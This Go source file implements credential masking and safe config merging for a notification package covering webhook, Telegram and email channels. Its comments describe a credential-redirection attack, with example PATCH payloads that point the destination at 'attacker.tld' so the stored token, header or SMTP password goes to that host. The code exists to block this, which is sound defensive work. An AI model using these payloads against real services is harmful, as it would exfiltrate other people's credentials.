package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for masked values. When the API echoes credentials, the real content is replaced with a value carrying this prefix,
// and when the update API receives a value with this prefix it is understood as "keep the stored original unchanged".
//
// A prefix is used rather than an empty string or a fixed constant so that a bit of identifying information can be carried along
// (see MaskedValue), letting users tell "which bot this is" without re-pasting the secret.
const MaskedPrefix = "__masked__"

// MaskedValue produces a masked value:
//
//	"__masked__"              original too short; no hint given
//	"__masked__:…ab12cd"      carries the last 6 characters of the original as an identifying hint
//
// Exposing only the last 6 characters is deliberate: a Webhook URL's identifying information is in its last segment (e.g. the WeCom key,
// the Feishu bot id), while the prefix is identical across bots and has no identifying value. The last 6 characters are not enough to
// recover the credential, but enough for the person configuring it to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. unmodified after the API echoed it).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with the channel's credential fields replaced by masked values.
//
// An unknown channel type returns an empty map rather than the original config: better to have the UI show "config unavailable"
// than to spit back raw content that may contain credentials when the channel type can't be recognized.
// Non-credential fields are kept as-is so the UI can display them normally.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures like headers are treated as a single credential as a whole: deciding per sub-key would require every channel
		// to declare yet another set of "which sub-keys are credentials" rules, a complexity far beyond the benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination changed, but the caller did not state anything about
// the credential fields". It is returned instead of silently allowing or silently dropping the credentials; see PrepareConfigUpdate for why.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys not explicitly stated
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "Destination (" + strings.Join(e.Changed, ", ") + ") changed; please re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") as well: enter new values, or explicitly leave them empty to indicate no credentials are needed. " +
		"The original credentials are only valid for the old destination; reusing them would hand them to the new one."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive case of "destination changed".
//
// It replaces the bare MergeConfig on the channel update path and closes this demonstrably working path:
// the destination (where messages go) and the credentials (which identity sends them) are separate fields, and MergeConfig
// always keeps stored values for "keys not mentioned". So anyone who can PATCH a channel could, by **changing only the address
// and saying nothing about the credentials**, make the server send the real stored credentials to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → hands over username and password after STARTTLS
//
// This path is completely silent and doesn't rely on redirects (so rejecting cross-host redirects doesn't stop it),
// and it directly defeats the purpose of this package's masking: "credentials are never echoed to the browser".
//
// Rule: as soon as any destination key is changed to a new value, the caller must explicitly state each **and every** credential key:
//   - provide a new value → use the new value
//   - explicitly pass an empty string → the field no longer needs a credential (keeps clear semantics)
//   - echo the masked value back / omit the key entirely → rejected
//
// The third case is rejected too because a "masked value" means exactly "reuse the old credential", and the old credential
// is only valid for the old destination. "Automatically dropping the credentials" is deliberately not done here: for optional credential fields
// (webhook headers, email password) that would silently become "auth is gone but the API returns 200",
// which is harder to troubleshoot than an error. Better to have the operator re-enter once.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel type %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (e.g. webhook headers is an object) embeds the masked literal,
	// the caller has stuffed the "keep original" sentinel inside a structure. MergeConfig only treats "a string
	// with the prefix" as masked, so this form would be stored as an ordinary object as-is; the literal
	// "__masked__" would actually land in the database, and later auth would silently break with no error. Better to reject it.
	//
	// This check must come **first**: when the address hasn't changed there is an early return, so placing it later would
	// only cover the "address changed" path (the first version put it in the wrong place, and the tests caught it immediately).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that were actually changed. A masked value equals "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged: do a normal merge (masked values keep the original, empty strings clear, everything else overwrites).
		return MergeConfig(stored, incoming), nil
	}

	// Address changed: require an explicit statement for each credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submissions that embed the masked sentinel inside non-string structures.
//
// The masking mechanism assumes "the whole value is a string". For object fields like webhook headers,
// they can only be masked as a whole (written as the string "__masked__") or submitted as a whole; stuffing the sentinel inside the object
// can neither express "keep unchanged" nor avoid being stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("the content of field %s contains the masked marker %q: this field can only be left empty as a whole to keep it, or submitted as a whole with a new value; masked placeholders cannot be embedded inside the structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares whether two config values are equivalent. JSON serialization is used for comparison to also handle
// type differences: the port submitted by the frontend is a number while the one read back from the database is a float64, so a plain == would misjudge.
//
// "Empty" must be normalized before comparing: an empty string and "key absent" are the same state in this config model,
// because MergeConfig treats an empty string as an explicit clear and deletes the key. Without normalization, an
// optional destination field that is always left empty (Telegram's base_url is the only such field: empty means the
// official address) would go down this path:
//
//	base_url:"" stored at creation  →  key deleted by MergeConfig on the first save
//	→ on the second save incoming is "" and stored lacks the key, judged as "address changed"
//	→ credentials are masked values → 400 "destination changed; please re-enter the credential fields"
//
// After that every save would fail unless the user re-pasted the Bot Token, even though they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a config value is "empty".
// The definition must match MergeConfig's clear check (strings.TrimSpace(s) == ""),
// otherwise a gap appears where "MergeConfig thinks it should be deleted, sameConfigValue thinks it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, for updating channel config.
//
// Rules:
//   - keys in incoming whose value is masked → keep the stored original (the user didn't change this field)
//   - keys in incoming whose value is an empty string → treated as an explicit clear; the key is deleted
//   - other keys → overwritten with the incoming value
//   - keys in stored but not in incoming → kept (partial update semantics)
//
// Whether an empty string counts as "clear" must be explicit: the frontend form submits unfilled fields as empty strings,
// and treating that as a valid value would genuinely clear fields "left empty to keep the original".
// Explicit clearing is chosen here because, when a wrongly set field needs to be cleared, the user has no other way to express it
// (dropping the field could distinguish "not provided" from "provided empty", but the UI doesn't use that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unmodified; keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
